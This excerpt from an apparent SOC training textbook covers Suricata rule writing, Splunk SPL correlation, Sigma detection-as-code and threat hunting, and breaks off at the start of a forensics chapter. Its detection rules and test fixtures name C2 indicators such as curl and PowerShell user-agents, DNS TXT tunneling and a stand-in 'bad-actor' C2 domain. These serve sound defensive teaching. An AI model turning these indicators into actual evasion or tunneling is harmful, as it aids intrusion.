- Configure Suricata IDS (`AF_PACKET`) vs inline IPS (`NFQUEUE`) modes, `HOME_NET`, `EXTERNAL_NET`, and `suricata.yaml` variables.
- Write and dissect Suricata rules using modern **sticky buffers** (`http.uri`, `http.user_agent`, `dns.query`, `tls.sni`), `content`, `nocase`, `offset/depth`, `distance/within`, `pcre`, `flow`, and **`flowbits`**.
- Query **Suricata `eve.json`** across event types (`alert`, `flow`, `http`, `dns`, `tls`, `fileinfo`, `anomaly`, `drop`, `stats`).
- Manage rule lifecycles (**Emerging Threats Open**, `suricata-update`, avoiding `sid` collisions).
- Tune noisy alerts safely (`threshold.config`, `suppress`, **`pass` vs `drop` ordering**, and offline PCAP regression testing `suricata -r`).

Prerequisites: Chapters 69 (IDS/IPS Concepts) and 74 (Zeek).

---

## 75.1 Suricata Architecture, `HOME_NET` & EVE JSON Schema (P4-152, P4-157, P4-161)

| Mode / Setting | Purpose | Operational Note |
| :--- | :--- | :--- |
| **`AF_PACKET` (IDS passive)** | Multi-threaded zero-copy packet capture on Linux | High speed passive monitoring; check `stats.log` `kernel_drops` |
| **`NFQUEUE` / `AF_PACKET` IPS** | Inline packet inspection permitting **`drop`** / **`reject`** | Requires careful staging (`alert` -> `drop`) |
| **`$HOME_NET` / `$EXTERNAL_NET`** | Internal CIDRs vs `any` / `!$HOME_NET` in `suricata.yaml` | **Warning:** Setting `EXTERNAL_NET: "!$HOME_NET"` misses **internal East-West** attacks (`HOME_NET -> HOME_NET`)! |
| **`eve.json`** | Unified structured JSON output log | Contains `timestamp`, `flow_id`, `community_id`, `src_ip`, `dest_ip`, `proto`, `app_proto`, `event_type`, `alert.signature_id` |

### Correlating Suricata & Zeek via **`community_id`**
Both Suricata `eve.json` and Zeek support **`community_id`** (a deterministic hash of the 5-tuple!). When a Suricata `alert` fires on `eve.json`, copying `community_id` finds the exact matching Zeek `conn.log` / `files.log` / `http.log` session instantly!

```bash
# Inspect Suricata configuration syntax before reloading rules in production
sudo suricata -T -c /etc/suricata/suricata.yaml

# Query eve.json alerts quickly with jq (signature, severity, src -> dst, community_id)
jq -r 'select(.event_type=="alert") | [.timestamp, .alert.severity, .alert.signature_id, .src_ip, .dest_ip, .dest_port, .alert.signature] | @tsv' /var/log/suricata/eve.json | head -n 20
```

---

## 75.2 Suricata Rule Syntax, Keywords & `flowbits` (P4-153 to P4-156)

Modern Suricata rules use **sticky buffers** (`http.uri;`, `http.header;`, `dns.query;`, `tls.sni;`) so the engine searches *only* that parsed field instead of scanning the entire packet payload—making rules faster and cutting false positives!

```text
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"SOC C2 Suspicious PowerShell User-Agent to Raw IP"; flow:established,to_server; http.user_agent; content:"PowerShell/"; nocase; http.host; pcre:"/^\d{1,3}(\.\d{1,3}){3}(:\d+)?$/"; classtype:trojan-activity; sid:9100001; rev:1;)
```

### Must-Know Rule Keywords for Interviews & Tuning
| Keyword | Function | Practical Example / Why It Matters |
| :--- | :--- | :--- |
| **`flow:established,to_server`** | Matches only validated TCP handshakes heading to server | Stops blind single-packet spoofed `SYN` false alarms! |
| **`content` + `nocase`** | Exact fast byte/string match (case-insensitive with `nocase`) | Always include a static `content` pre-filter *before* slow `pcre` regex! |
| **`offset` / `depth`** | Search within first `depth` bytes starting at `offset` from buffer start | Example: check `MZ` (`4D 5A`) at `offset:0; depth:2;` in file downloads |
| **`distance` / `within`** | Relative offset/window *after the previous `content` match* | Ensures two patterns appear near each other, not pages apart |
| **`flowbits:set` / `isset`** | Multi-packet state tracking across a session (`flowbits:set,is_pdf; flowbits:noalert;`) | Alert on Packet 2 *only if* Packet 1 already occurred in the same flow! |
| **`dsize`** | Checks payload size (`dsize:>500`) | Catches oversized ICMP tunnels or tiny fixed C2 packets |

> **SAMJHO (Hinglish)**
> Suricata rule likhte waqt 3 rules kabhi mat todna:
> 1. **`flow:established,to_server`** zaroor lagao taaki spoofed/half-open garbage par rule na baje!
> 2. **`pcre` (regex)** akela bahut slow hota hai — hamesha pehle ek fast **`content:"..."`** pre-filter do!
> 3. Sticky buffers (`http.uri;`, `tls.sni;`, `dns.query;`) use karo, aur local custom rules ka `sid` **`9000000+`** range mein rakho taaki Emerging Threats ke SIDs se collide na ho!

---

## 75.3 Rule Lifecycle, Tuning & False-Positive Suppression (P4-158 to P4-160)

1. **Rule Sources (`suricata-update`):** Pulls **Emerging Threats (ET) Open/Pro** rules cleanly, manages `disable.conf` / `modify.conf`, and triggers live reload (`kill -USR2 $(pidof suricata)` or `suricatasc -c reload-rules`).
2. **Tuning Noisy Alerts (`threshold.config`):**
   - **`suppress`:** Silence a specific noisy `sid` **ONLY for a verified safe IP** (`track by_src, ip 10.10.5.9`)—never disable the whole rule globally if it protects other subnets!
   - **`threshold` (`type both / limit`):** E.g., fire alert once per 60s instead of flooding SIEM with 5,000 duplicate scan alerts (`count 10, seconds 60`).
3. **Inline Rule Order (`pass` -> `drop` -> `alert`):** Always inspect `suricata.yaml` action-order so explicit allowlist **`pass`** exceptions run cleanly before **`drop`** rules when safe-listing critical partners.
4. **Validation (`suricata -r`):** Replay both a **known-bad PCAP** (must fire!) and a **benign baseline PCAP** (must stay silent!) before committing any new rule.

---

## Lab 75.1: Write, Test & Tune a Custom Suricata Rule Offline

```bash
# 1. Create a local rule catching HTTP EXE download masquerading or suspicious curl UA
cat << 'EOF' > /tmp/local_soc.rules
alert http any any -> any any (msg:"SOC TEST Curl User-Agent Outbound"; flow:established,to_server; http.user_agent; content:"curl/"; sid:9100050; rev:1;)
EOF

# 2. Validate rule syntax & test against a local PCAP
suricata -T -S /tmp/local_soc.rules
suricata -r test_web.pcap -S /tmp/local_soc.rules -l /tmp/suri_out/
jq -r 'select(.event_type=="alert") | [.src_ip, .dest_ip, .http.http_user_agent, .alert.signature] | @tsv' /tmp/suri_out/eve.json
```

---

## Common Mistakes

1. Setting `$EXTERNAL_NET` to `!$HOME_NET` across all rules and silently missing **East-West lateral movement** rules (`$HOME_NET -> $HOME_NET`)!
2. Using slow `pcre` without a fast `content` anchor—causing CPU spikes and `capture.kernel_drops`.
3. Disabling a rule globally (`disable.conf`) because of one noisy QA server instead of scoping a targeted `suppress by_src` exception.

---

## Chapter 75 Summary

- Suricata inspects traffic multi-threaded (`AF_PACKET`/`NFQUEUE`) and outputs unified **`eve.json`** linked to Zeek via **`community_id`**.
- High-quality signatures combine **`flow:established`**, **sticky buffers** (`http.uri`, `tls.sni`, `dns.query`), fast **`content`** anchors before `pcre`, and **`flowbits`** for multi-packet state.
- Tune safely using scoped `suppress`/`threshold`, manage ET rules with `suricata-update`, and regression-test every rule with `suricata -r`.

> **SAMJHO (Hinglish)**
> Suricata interview mein agar ye 4 cheezein bol doge to panel impress ho jayega:
> - **`eve.json`** + **`community_id`** se Suricata alert seedha Zeek `conn.log` se jud jaata hai.
> - **`$EXTERNAL_NET: "!$HOME_NET"`** internal East-West attacks ko miss kar deta hai!
> - **False positive tuning** mein poora rule disable nahi karte — specific server ke liye `threshold.config` mein `suppress by_src` lagate hain, aur har rule ko `suricata -r test.pcap` se test karte hain!

---

## Chapter 75 Questions

### Section A: Multiple Choice
1. Which Suricata keyword ensures a multi-step signature triggers on Packet 2 *only if* a specific condition was already observed earlier in the same TCP flow?
   A. `dsize`
   B. **`flowbits`** (`set` / `isset`)
   C. `nocase`
   D. `depth`
2. In `eve.json` and Zeek logs, which shared identifier allows instant 1-to-1 pivoting from a Suricata IDS alert to the exact Zeek connection/file metadata?
   A. `sid`
   B. **`community_id`**
   C. `ttl`
   D. `classtype`
3. Why should a Suricata rule include a literal `content` match alongside a `pcre` regular expression?
   A. `pcre` does not work on HTTP
   B. Suricata's fast-pattern matcher uses `content` first so expensive regex `pcre` only evaluates packets containing that anchor string
   C. `content` disables encryption
   D. `pcre` requires root privileges

### Section B: Short Answer
1. Explain the East-West blind spot caused by setting `EXTERNAL_NET: "!$HOME_NET"` in Suricata rules.
2. What is the difference between `suppress` and `threshold` in Suricata alert tuning?

### Section C: Scenario
1. A rule (`sid:2024001`) fires 3,000 alerts per day because an authorized internal backup tool (`10.2.0.50`) legitimately transfers raw `.zip` streams to `10.2.0.90`. How do you tune out the noise safely without blinding detection for user laptops?

### Section D: Practical
1. Write a Suricata rule (`sid:9200010`) that alerts when any internal host (`$HOME_NET`) queries a DNS domain containing `.onion.ws` (`dns.query`).

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Rules written as `$EXTERNAL_NET -> $HOME_NET` ignore traffic where both source and destination are inside `$HOME_NET`, blinding East-West lateral movement detection. (2) `suppress` completely silences matching alerts for a scoped IP/track; `threshold` rate-limits how often alerts fire (e.g., 1 alert per 60s).
- **Section C:** Add a scoped `suppress` entry in `threshold.config` matching `gen_id 1, sig_id 2024001, track by_src, ip 10.2.0.50` (and document the business justification + ticket in change control), leaving the rule active for all other hosts.
- **Section D:** `alert dns $HOME_NET any -> any any (msg:"SOC DNS Query to Tor2Web .onion.ws"; dns.query; content:".onion.ws"; nocase; sid:9200010; rev:1;)`

---

# Chapter 76: SIEM Integration, Log Normalization and Splunk SPL Correlation

Module 91  |  Index topics P4-162 to P4-171

### Chapter Overview

A **SIEM (Security Information and Event Management)** platform (Splunk, Microsoft Sentinel, Elastic, QRadar) sits at the center of the SOC—collecting logs from firewalls, proxies, Zeek, Suricata, Active Directory, and EDRs, normalizing messy vendor fields into common schemas (**CIM** / **ECS**), enriching them with **GeoIP / Asset Inventory / Threat Intel**, and running scheduled **correlation searches** to surface actionable incidents. Writing fast, scalable **Splunk SPL** (`tstats`, `stats`, `eval`, `rex`, `lookup`) without killing search head performance is a core L2 interview test.

After this chapter you will be able to:

- Map the SIEM pipeline: **Forwarders -> Collectors (Syslog/Kafka/API) -> Parsing & Normalization (`CIM`/`ECS`) -> Hot/Warm/Cold Indexing -> Search Heads -> Alert Engine / Case Management**.
- Contrast **Splunk CIM (Common Information Model)** vs **Elastic ECS (Elastic Common Schema)** and explain why schema drift breaks detections.
- Enrich raw events using **Lookups / Assets / Identity / GeoIP / ASN / Threat Intel** (`lookup` cmd).
- Write practical **Splunk SPL** queries (`index=`, `sourcetype=`, `stats`, `timechart`, `eval`, `where`, `rex`, `lookup`, **`tstats`**) and explain why `join` and `transaction` fail at scale!
- Design **Risk-Based Alerting (RBA)** correlation rules and track SIEM operational KPIs (**ingestion delay**, **MTTD**, **MTTR**, **FP rate**, **scheduled search failures**).

Prerequisites: Chapters 73 (Log Attribution) and 74–75 (Zeek/Suricata).

---

## 76.1 SIEM Architecture, Collection & Normalization (`CIM` / `ECS`) (P4-162 to P4-165)

| Pipeline Stage | Function | Operational Failure Risk |
| :--- | :--- | :--- |
| **Collection & Transport** | Agents (Splunk UF/Beats), TCP+TLS Syslog, Kafka queues, Cloud API pulls | Buffering/backpressure drops events during bursts if queues/collectors aren't monitored |
| **Parsing & Extraction** | Timestamp extraction (`UTC`), regex/JSON field parsing | **Schema Drift:** Vendor update changes log order -> regex breaks -> detection silently stops firing! |
| **Normalization (`CIM`/`ECS`)** | Maps `srcaddr`/`client_ip`/`id.orig_h` all into canonical **`src_ip`** (or `source.ip`) | Lets **one** correlation rule scan Palo Alto, Cisco ASA, Zeek, and AWS VPC logs together! |
| **Storage Tiers** | **Hot** (SSD fast search) -> **Warm** -> **Cold** (archive) -> Frozen | Searching 90 days across Cold buckets slows down alerts unless Data Models (`tstats`) are used |
| **Enrichment** | Adds Asset criticality (`CMDB`), User dept/VIP (`Identity`), GeoIP/ASN, Threat Intel | Turns `"10.10.4.9 -> 45.x.x.x"` into `"CRITICAL: Finance-Payroll-Server -> Known Ransomware C2"` |

> **SAMJHO (Hinglish)**
> **CIM (Splunk) / ECS (Elastic)** ka matlab ek lines mein samjho: Cisco firewall IP ko `srcaddr` bolta hai, Zeek `id.orig_h` bolta hai, aur Windows `IpAddress` bolta hai — Normalization in sab ko ek hi standard naam **`src_ip`** (`source.ip`) mein badal deta hai taaki SOC analyst ek hi rule likh kar poori company search kar sake!

---

## 76.2 Splunk SPL Mastery & Performance Traps (P4-166, P4-167, P4-169)

### Essential Splunk SPL Commands Every SOC Analyst Must Know

```spl
# 1. Always constrain index, sourcetype, and earliest/latest time FIRST!
index=network sourcetype IN ("pan:traffic","zeek:conn") earliest=-24h
| where dest_port IN (22, 3389, 445, 5985) AND action="allowed"
| stats count dc(dest_ip) as unique_targets values(dest_port) as ports sum(bytes_out) as total_bytes by src_ip
| where unique_targets > 10
| sort - unique_targets
```

| SPL Command | What It Does | SOC Use Case |
| :--- | :--- | :--- |
| **`stats`** | Aggregates counts, sums, `dc()` (distinct count), `values()` | Catch scan fan-outs (`dc(dest_ip)`), brute force (`count by user`) |
| **`timechart`** | Plots metrics across time buckets (`span=15m`) | Spot sudden midnight traffic/NXDOMAIN spikes |
| **`eval`** | Creates/transforms calculated fields (`eval mb=round(bytes/1048576,2)`) | Calculate upload byte ratios, flag `if()` severity conditions |
| **`where` vs `search`** | `where` compares two fields (`where bytes_out > bytes_in*5`) | Essential for exfil ratios and string/regex field comparisons |
| **`rex`** | Extracts ad-hoc regex named groups (`rex field=url "(?<domain>[^/]+)"`) | Pull domains/hashes when parser didn't extract a field |
| **`lookup`** | Joins event field against CSV/KV asset or threat-intel table | Check `asset_criticality`, `is_authorized_scanner`, IOC match |
| **`tstats`** | Queries **indexed/Data Model accelerated summaries** (`summariesonly=t`) | Runs **100x faster** than raw event search across months of logs! |

### Interview Trap: Why Avoid `join` and `transaction` in Scheduled Correlation Rules?
- **`join`:** Runs a subsearch capped at default **50,000 rows** and `60s` timeout—**silently truncating results** on busy enterprise indexes without telling you!
- **`transaction`:** Holds huge stateful memory grouping events together and crashes/truncates under high volume.
- *Best Practice:* Use **`stats values(...) min(_time) max(_time) by key`** instead of `transaction` or `join` whenever possible!

---

## 76.3 Correlation Rules, RBA & SIEM Governance (P4-167, P4-168, P4-170, P4-171)

- **Risk-Based Alerting (RBA):** Instead of paging analysts on every noisy single rule (like *1 `curl` UA* or *1 failed login*), RBA assigns small **risk points** (`+15` `curl`, `+25` `encoded PowerShell`, `+40` `rare external IP`) to an entity (`host` or `user`). When an entity's 24-hour **Risk Score crosses `100`**, one high-confidence Notable Alert fires! This crushes alert fatigue while catching low-and-slow multi-stage attacks.
- **SIEM Security & Access Control:** Enforce **RBAC**, restrict search roles by index, mask **PII/secrets** (`Authorization` headers/passwords stripped at ingestion!), enable immutable SIEM audit logs (`_audit` — catch insiders deleting/suppressing searches!), and test detection rules using synthetic/replayed test logs.

```spl
# Fast Data Model search via tstats (searches millions of Network_Traffic logs in seconds!)
| tstats summariesonly=t count dc(All_Traffic.dest_ip) as targets sum(All_Traffic.bytes_out) as bytes_out
  from datamodel=Network_Traffic where All_Traffic.action="allowed"
  by All_Traffic.src_ip, All_Traffic.dest_port
| rename All_Traffic.* as *
| where targets > 25
```

---

## Lab 76.1: Write Multi-Signal SPL Correlation & Replace Slow `join`

```spl
# Task: Correlate Firewall outbound allow + Suricata/Zeek alerts per host using stats (NO join!)
(index=firewall action="allowed" bytes_out>5000000) OR (index=ids event_type="alert")
| eval alert_sig=if(index=="ids", alert_signature, null())
| stats sum(bytes_out) as total_upload values(alert_sig) as ids_alerts dc(index) as log_sources by src_ip
| where log_sources >= 2
| sort - total_upload
```

---

## Common Mistakes

1. Running un-bounded `index=*` searches or using `join` / `transaction` in scheduled correlation rules—causing silent 50,000-row truncation and missed intrusions!
2. Leaving raw `Authorization: Bearer ...` or passwords unmasked inside proxy/web SIEM indexes.
3. Never monitoring **`_internal` / scheduled search skip ratios** and parser error logs—a failing scheduled search means blind spots for weeks.

---

## Chapter 76 Summary

- SIEM pipelines collect (`TCP/TLS syslog`, agents, Kafka), normalize (**CIM / ECS**), enrich (`CMDB`, `GeoIP`, `Threat Intel`), index (`Hot/Warm/Cold`), and correlate.
- Master Splunk SPL **`stats`**, **`eval`**, **`where`**, **`rex`**, **`lookup`**, and accelerated **`tstats`**—while avoiding **`join`/`transaction`** truncation traps.
- **Risk-Based Alerting (RBA)** aggregates weak signals across sources into high-confidence entity notables, cutting alert fatigue dramatically.

> **SAMJHO (Hinglish)**
> Splunk/SIEM interview ke 3 guaranteed questions:
> 1. **`join` aur `transaction` kyon avoid karte hain?** Kyunki default `50,000` rows par silently truncate ho jaate hain aur RAM kha jaate hain — iski jagah **`stats`** ya **`tstats`** use karo!
> 2. **CIM / ECS kya hai?** Alag vendors ke field names ko ek standard schema (`src_ip`, `dest_port`) mein normalize karna.
> 3. **RBA (Risk-Based Alerting) kya hai?** Chhote-chhote suspicious signals ko points (`+20`, `+40`) dekar ek host/user ka total Risk Score `>= 100` hone par ek hi high-confidence alert fire karna!

---

## Chapter 76 Questions

### Section A: Multiple Choice
1. Why is **`tstats`** dramatically faster than standard `index=firewall | stats ...` across 60 days of network logs in Splunk?
   A. It skips all firewall records
   B. It queries pre-computed accelerated **Data Model summaries** (`.tsidx` metadata) instead of decompressing raw event text
   C. It disables normalization
   D. It searches only the last 5 minutes
2. What critical risk occurs when a Splunk scheduled correlation rule uses `| join src_ip [search ...]` on a high-volume proxy index?
   A. Syntax error
   B. Subsearches silently truncate at 50,000 results / timeout, causing missed alerts without raising an obvious error
   C. Logs get deleted from disk
   D. All fields become lowercase
3. How does **Risk-Based Alerting (RBA)** reduce SOC alert fatigue while catching subtle multi-step attacks?
   A. By deleting low-severity logs before indexing
   B. By scoring individual weak indicators against an asset/user and triggering a single high-fidelity Notable when cumulative risk crosses a threshold
   C. By turning off firewall logging
   D. By emailing users directly

### Section B: Short Answer
1. Explain **Schema Drift** and how it silently breaks SIEM detections.
2. What is the difference between **Splunk CIM** and **Elastic ECS**?

### Section C: Scenario
1. A scheduled detection query checks `index=fw src_ip=* | stats count by src_ip` every 15 minutes, but after a firewall firmware upgrade, the vendor renamed the field to `SourceIP` in JSON. Alerts drop to zero. How would you prevent and detect this monitoring gap?

### Section D: Practical
1. Write a Splunk SPL query on `index=proxy` to list the top 10 users (`user`) whose total outbound `bytes_out` exceeds `50 MB` (`52428800` bytes) to domains never seen in `top_1m_domains.csv` (or simply group by `user, dest_host` and filter `total_out > 52428800`).

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) When an upstream device/log update alters formatting or field names, causing SIEM parsers/regexes to fail and correlation rules to miss matching events silently. (2) Both are vendor-neutral field-naming schemas allowing unified detection queries across heterogeneous log sources—CIM for Splunk, ECS for Elastic.
- **Section C:** Use normalized CIM/ECS mappings verified via CI/CD log regression tests during upgrades, and maintain a **SIEM Data Freshness / Parser Health alert** firing whenever expected mandatory fields (`src_ip`, `action`) drop to 0% populated!
- **Section D:** `index=proxy | stats sum(bytes_out) as total_out dc(url) as urls by user, dest_host | where total_out > 52428800 | sort - total_out | head 10`

---

# Chapter 77: Detection Engineering (Sigma, MITRE ATT&CK) and Threat Hunting

Module 92  |  Index topics P4-172 to P4-181

### Chapter Overview

Top-tier SOCs don't wait passively for vendor alerts—they build custom detections (**Detection Engineering**) mapped to **MITRE ATT&CK**, manage rules like software (**Detection-as-Code** with **Sigma YAML**, Git, and unit tests), measure **Precision & Recall**, and proactively search for hidden adversaries (**Hypothesis-Driven Threat Hunting**). Understanding Sigma, ATT&CK mapping caveats, and hunting hypotheses moves you straight into L2/L3 capability territory.

After this chapter you will be able to:

- Execute the **Detection Engineering Lifecycle** (Problem Statement -> Hypothesis -> Data Source -> Logic -> Unit Test -> Peer Review -> Deploy -> Tune -> Retire).
- Map detections accurately to **MITRE ATT&CK** (`Tactic -> Technique -> Sub-Technique -> Data Component -> Procedure`), avoiding blind coverage-heatmap myths.
- Write vendor-neutral **Sigma YAML** rules (`logsource`, `detection`, `condition`, `falsepositives`, `level`) and convert them via `sigma-cli` to Splunk/Elastic/Sentinel.
- Measure **Precision**, **Recall**, True/False Positives & Negatives, and **Alert Fatigue / Time-to-Triage**.
- Design **Threat Hunting Hypotheses** (`Intelligence-led`, `Anomaly-led`, `TTP-led`) across DNS, Proxy, NetFlow, Zeek, and Endpoint logs, backed by **Purple-Team Validation**.

Prerequisites: Chapters 71–76 (DNS C2, Beaconing, Zeek, Suricata, SIEM).

---

## 77.1 Detection Engineering Lifecycle & MITRE ATT&CK (P4-172, P4-173)

| Lifecycle Phase | Deliverable / Action |
| :--- | :--- |
| 1. **Threat Model & Hypothesis** | Define exact attacker behavior (`Procedure`, e.g., *Impacket wmiexec over TCP 135 + WinRM/SMB*), not vague "detect hackers" |
| 2. **Data Source Validation** | Verify required telemetry exists (`Sysmon 1 + 3`, `Zeek conn.log/smb`, `Win 4688`) across all subnets |
| 3. **Analytic Design & Unit Test** | Write logic + **positive (known-bad) & negative (benign) test fixtures** |
| 4. **Peer Review & Staged Rollout** | Review query cost, check false positives in **shadow/pilot** mode before paging SOC |
| 5. **Governance & Retirement** | Assign **detection owner**, review hit rate & precision quarterly, retire stale dead rules |

### MITRE ATT&CK Mapping Caveat (Interview Gold!)
- **Tactic (`Why`):** E.g., `TA0008 Lateral Movement` or `TA0011 Command and Control`.
- **Technique / Sub-technique (`How`):** E.g., `T1071.004` Application Layer Protocol: DNS; `T1021.002` SMB/Windows Admin Shares.
- **Mapping Trap:** Turning a single ATT&CK cell "green" because you have *one* noisy Sigma rule does **NOT** mean you detect every procedure under that technique! Always track coverage at the **Procedure + Data Component** level.

---

## 77.2 Detection-as-Code with Sigma & Precision/Recall Metrics (P4-174 to P4-176)

**Sigma** is the open YAML standard for SIEM signatures—write a detection *once* in Git, version-control it with PR reviews, test it in CI, and compile it (`sigma convert -t splunk` / `kusto` / `lucene`) for any SIEM!

```yaml
title: Potential DNS Tunneling or High-Volume TXT Queries
id: 7a8b9c10-2233-4455-8899-aabbccddeeff
status: test
description: Detects internal hosts issuing excessive DNS TXT queries indicative of C2 tunneling.
logsource:
  category: dns
detection:
  selection:
    query_type: TXT
  filter_legit_mail:
    query|endswith:
      - '._domainkey.*'
      - '.spf.'
  condition: selection and not filter_legit_mail | count(query) by src_ip > 50
falsepositives:
  - Mail servers performing DKIM/SPF validation
level: high
tags:
  - attack.command_and_control
  - attack.t1071.004
```

### Precision vs Recall Trade-Off
| Metric | Formula | What It Tells SOC Management |
| :--- | :--- | :--- |
| **Precision** | `TP / (TP + FP)` | *"Out of 100 alerts fired, how many were real attacks?"* Low precision = **Alert Fatigue**! |
| **Recall** | `TP / (TP + FN)` | *"Out of 100 real attacks, how many did we catch?"* Low recall = **Silent Breaches**! |

> **SAMJHO (Hinglish)**
> **Precision vs Recall** aur **Sigma** interview ke hottest topics hain:
> - **Precision** low ho to SOC team 1,000 jhoote alerts (False Positives) mein thak jaati hai (**Alert Fatigue**); **Recall** low ho to asli hacker chupchap nikal jaata hai (**False Negatives**)!
> - **Sigma** ek YAML format hai jisse tum ek hi detection rule Git mein likh kar CI se Splunk, Sentinel (KQL), ya Elastic mein convert kar sakte ho (**Detection-as-Code**)!

---

## 77.3 Hypothesis-Driven Threat Hunting & Purple Teaming (P4-177 to P4-181)

**Threat Hunting** assumes an attacker may *already* be inside bypassing automated alerts. Good hunts start with a concrete **Hypothesis**, NOT random dashboard clicking:

| Hunt Type | Example Hypothesis | Telemetry Pivots Used |
| :--- | :--- | :--- |
| **TTP-Led (MITRE)** | *"Adversaries may use SOCKS/SSH dynamic pivoting from DMZ servers to scan internal DBs."* | `ss`/`Zeek conn.log` `S0/REJ` fan-out from DMZ IPs + `ssh -D` cmdline |
| **Anomaly-Led** | *"Compromised workstations may beacon over TLS to rare external ASNs with low jitter."* | NetFlow/Zeek `CV < 0.25` + `dc(src_ip) <= 2` + unknown JA3/cert |
| **Intelligence-Led** | *"APT group X targets exposed Edge/VPN appliances using CVE-Y followed by web shells."* | Reverse proxy `POST` 200s on admin URIs + unexpected `sh`/`python` child procs |

### Closing the Hunt Loop (Never Hunt Without Output!)
Every threat hunt concludes with one of three artifacts in your **Hunt Notebook**:
1. **True Positive Incident:** Escalate to IR containment immediately.
2. **New Automated Detection Rule:** Convert the working hunt query into a tested **Sigma / Suricata / SPL rule** so the SOC catches it automatically next time!
3. **Telemetry Gap Logged:** E.g., *"Encrypted DoH bypassed DNS logs — open ticket to block public DoH & enable Sysmon 22."*
- **Purple-Team Validation:** Periodically run controlled **Atomic Red Team** / PCAP replay exercises alongside Red Teamers to verify whether alerts actually trigger (**Rule Regression Testing**).

---

## Lab 77.1: Convert a Hunt Query into a Detection-as-Code Fixture Checklist

```yaml
# Example Positive & Negative Unit Test Fixture for Sigma CI Verification
positive_test:
  src_ip: "10.20.5.44"
  query_type: "TXT"
  query: "a9f82b1c4e9901d2.c2.bad-actor.xyz"
  expected_alert: true

negative_test:
  src_ip: "10.20.1.15"
  query_type: "TXT"
  query: "selector1._domainkey.microsoft.com"
  expected_alert: false
```

---

## Common Mistakes

1. Turning MITRE ATT&CK Navigator green after writing one generic rule—ignoring **specific procedures and blind spots**.
2. Hunting randomly without writing down a falsifiable **hypothesis**, alternative benign explanations, and follow-up detections.
3. Pushing new detection rules straight to P1/P2 analyst queues without running **positive + negative unit tests** and checking alert precision first.

---

## Chapter 77 Summary

- **Detection Engineering** treats detections like code (`Git`, **Sigma YAML**, positive/negative unit tests, peer review, and owner governance).
- Balance **Precision** (`TP / (TP+FP)`) vs **Recall** (`TP / (TP+FN)`) to eliminate alert fatigue while closing ATT&CK **procedure-level** gaps.
- **Threat Hunting** tests structured TTP, Anomaly, or Intel hypotheses across network + endpoint data and graduates successful hunts into automated rules or logged telemetry gaps.

> **SAMJHO (Hinglish)**
> Threat Hunting matlab "bina alert ke shikaar par nikalna" — par bina plan ke nahi! Hamesha 3 steps follow karo: (1) Ek sharp **Hypothesis** likho (jaise *'Kya koi DMZ server internal subnet par SMB scan kar raha hai?'*), (2) Zeek/NetFlow/EDR mein hunt karo, aur (3) Agar kuch mile (ya koi gap dikhe) to usko **Sigma/SPL automated rule** ya **gap register** mein convert karo!

---

## Chapter 77 Questions

### Section A: Multiple Choice
1. A detection engineer writes a rule that catches **99% of attacks** (`high Recall`), but **95% of all alerts it generates are benign false positives**. Which metric is dangerously low?
   A. Recall
   B. **Precision**
   C. True Negative Rate
   D. MTTD
2. What problem does **Sigma** solve in modern SOC Detection Engineering?
   A. It replaces Ethernet switches
   B. It provides a standardized vendor-neutral YAML rule format that converts cleanly into Splunk, Elastic, Sentinel KQL, and other SIEM backends (**Detection-as-Code**)
   C. It performs full PCAP decryption without keys
   D. It blocks DDoS packets inline
3. Why does marking MITRE ATT&CK Technique `T1071` green on a heatmap after writing a single HTTP User-Agent rule create false confidence?
   A. MITRE ATT&CK does not include HTTP
   B. Adversaries execute dozens of different **procedures** (DNS, WebSockets, TLS, DoH) under `T1071`; one narrow rule leaves massive coverage gaps
   C. Sigma does not support ATT&CK tags
   D. Firewalls automatically fix `T1071`

### Section B: Short Answer
1. List the three main origins of **Threat Hunting Hypotheses**.
2. What are the two types of test fixtures required in a Detection-as-Code CI pipeline before deploying a rule?

### Section C: Scenario
1. Your threat hunt discovers a sneaky attacker pivoting via a custom Linux binary over `SSH -D`, and no SIEM alert fired. You contain the host. What two governance outputs should follow from your hunt notebook?

### Section D: Practical
1. Outline the minimal required top-level fields of a valid **Sigma YAML** detection rule.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Intelligence-led (IOCs/APT reports), Anomaly-led (statistical/behavioral outliers), and TTP-led (MITRE ATT&CK adversary behaviors). (2) Positive test fixtures (known malicious events that *must* alert) and Negative test fixtures (known benign edge cases that *must not* alert).
- **Section C:** (1) Build and unit-test a new automated detection rule (e.g., Sigma/SPL for `sshd`/SOCKS east-west fan-out or raw socket creation) so future attempts alert immediately; (2) Log any missing telemetry gap (e.g., `auditd execve` or East-West SPAN visibility) for engineering remediation.
- **Section D:** `title`, `id`, `status`, `logsource` (`category`/`product`), `detection` (`selection` + `condition`), `falsepositives`, `level`, and `tags` (MITRE ATT&CK).

---

# Chapter 78: Network Forensics, PCAP Tools and Chain of Custody

Modules 93 & 94  |  Index topics P4-182 to P4-201

### Chapter Overview

When an incident escalates toward regulatory reporting, insider-threat disciplinary action, or law enforcement, guesses and screenshots aren't enough—**evidence must be forensically sound, cryptographically hashed (`SHA-256`), and backed by an unbroken Chain of Custody**. At the technical level, responders must carve transferred files out of raw PCAPs (`tshark`, `NetworkMiner`, `editcap`, `mergecap`), collect **volatile live network evidence** before it evaporates, and document encrypted-traffic limits honestly.

After this chapter you will be able to:

- Explain `PCAP` vs `PCAPNG` internals (global headers, captured vs original length, interface/name resolution blocks, truncation flags).
- Operate CLI forensic packet utilities: **`tshark`**, **`tcpdump`**, **`editcap`**, **`mergecap`**, **`capinfos`**, **`dumpcap`**, and **`NetworkMiner`**.
- Reconstruct protocols and **carve transferred objects/files** (`HTTP`, `SMB`, `FTP`), verify **file magic bytes** vs MIME spoofing, and hash carved payloads (`SHA-256`).
- Enforce **Evidence Preservation & Chain-of-Custody principles**: original read-only copy, working copy, hashing at acquisition/transfer/analysis, WORM/immutable storage, legal hold.
- Collect **Volatile Network Evidence** in order of volatility (active sockets, ARP/neighbor cache, NAT/firewall state tables, DNS caches, cloud VPC flow/audit logs).

Prerequisites: Chapters 60 (Wireshark/tcpdump) and 74 (Zeek).

---

## 78.1 Forensic Packet Toolbelt & File Carving (P4-182 to P4-187)

| Tool | Primary Forensic Job | Essential Command / Usage |
| :--- | :--- | :--- |
| **`capinfos`** | Inspects capture metadata, duration, packet count, **SHA-256 hash**, and snaplen truncation | `capinfos -H evidence.pcapng` |
